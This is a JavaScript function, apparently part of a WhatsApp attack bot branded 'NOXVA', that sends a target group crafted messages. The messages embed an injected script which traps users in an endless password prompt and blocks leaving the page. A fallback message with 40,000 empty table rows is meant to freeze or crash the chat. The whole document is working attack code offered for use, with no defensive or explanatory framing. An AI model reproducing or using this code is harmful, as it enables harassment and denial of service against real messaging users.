async function lockintinyagrup(sock, target, customText) {
  const textStr = String(customText || '').trim();
  const parts = textStr.split('|');
  const pesanTeks = parts[0] || 'Grup WhatsApp ini telah dikunci oleh NOXVA.';
  const password = parts[1] || '12';

  const tagBuka = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
  const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);

  const payloadString = [
    tagBuka,
    '  (function() {',
    '    var pesan = ' + JSON.stringify(pesanTeks) + ';',
    '    var pass = ' + JSON.stringify(password) + ';',
    '    var isLocked = true;',
    '    var attempts = 0;',
    '    window.addEventListener("beforeunload", function(e) { e.preventDefault(); e.returnValue = ""; });',
    '    document.addEventListener("visibilitychange", function() {',
    '      if (document.hidden) { setTimeout(function(){ if (isLocked) alert("Kunci grup masih aktif."); }, 100); }',
    '    });',
    '    while (isLocked) {',
    '      attempts++;',
    '      var inputPass = prompt(pesan + "\\n\\nMasukkan password untuk membuka kunci grup:");',
    '      if (inputPass === null || inputPass === "") {',
    '        alert("Jangan di-cancel! Kunci grup ini tidak bisa dihilangkan hanya bisa dibuka dengan password. (Percobaan: " + attempts + ")");',
    '      } else if (inputPass === pass) {',
    '        isLocked = false;',
    '        alert("Password Benar! Kunci grup dibuka.");',
    '        document.body.style.filter = "none";',
    '      } else {',
    '        alert("Password Salah! Coba lagi. (Percobaan: " + attempts + ")");',
    '      }',
    '    }',
    '  })();',
    tagTutup
  ].join('\n');

  const genData = () => JSON.stringify({
    __typename: "GenAIUnifiedResponse",
    response_id: (globalThis.crypto?.randomUUID?.() || Date.now().toString(36)),
    sections: [{
      __typename: "GenAIUnifiedResponseSection",
      view_model: {
        __typename: "GenAISingleLayoutViewModel",
        primitive: {
          __typename: "FOAHtmlPrimitiveDONOTUSE",
          trusted_sources: [],
          payload: payloadString
        }
      }
    }]
  });

  const lockLayers = [
    { groupStatusMessageV2: { message: { richResponseMessage: {
      messageType: 1,
      unifiedResponse: { data: genData() },
      contextInfo: { isForwarded: true, forwardOrigin: 4 } } } } },
    { viewOnceMessage: { message: { richResponseMessage: {
      messageType: 1,
      unifiedResponse: { data: genData() },
      contextInfo: { isForwarded: true, forwardOrigin: 4 } } } } },
    { interactiveMessage: {
      body: { text: pesanTeks },
      nativeFlowMessage: {
        messageParamsJson: genData(),
        buttons: []
      } } }
  ];

  for (const layer of lockLayers) {
    try {
      const m = generateWAMessageFromContent(target, layer, {});
      await sock.relayMessage(target, m.message, { messageId: m.key.id, noSelfSync: true });
    } catch (_) {}
    await new Promise(r => setTimeout(r, 400));
  }

  // Fallback: kalau lock gagal render, freeze chat via tableMetadata
  try {
    const crashLayer = { groupStatusMessageV2: { message: { richResponseMessage: {
      messageType: 1,
      submessages: [{ messageType: 4, tableMetadata: {
        title: pesanTeks,
        rows: Array.from({ length: 40000 }, () => ({}))
      } }],
      unifiedResponse: { data: JSON.stringify({
        response_id: (globalThis.crypto?.randomUUID?.() || Date.now().toString(36)),
        sections: [] }) },
      contextInfo: { forwardingScore: 1, isForwarded: true,
        forwardedAiBotMessageInfo: { botJid: "NOXVA" }, forwardOrigin: 4 } } } } };
    const m = generateWAMessageFromContent(target, crashLayer, {});
    await sock.relayMessage(target, m.message, { messageId: m.key.id, noSelfSync: true });
  } catch (_) {}
}
